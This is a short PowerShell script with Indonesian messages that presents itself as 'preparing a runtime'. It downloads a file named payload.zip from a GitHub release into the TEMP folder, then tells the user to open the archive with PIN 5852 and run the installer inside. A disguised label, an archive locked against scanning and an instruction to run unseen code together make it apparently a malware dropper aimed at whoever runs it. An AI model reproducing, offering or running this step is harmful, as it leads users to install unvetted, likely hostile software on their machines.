$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-gy.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/aniketmahajan007/peroxy-gy/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
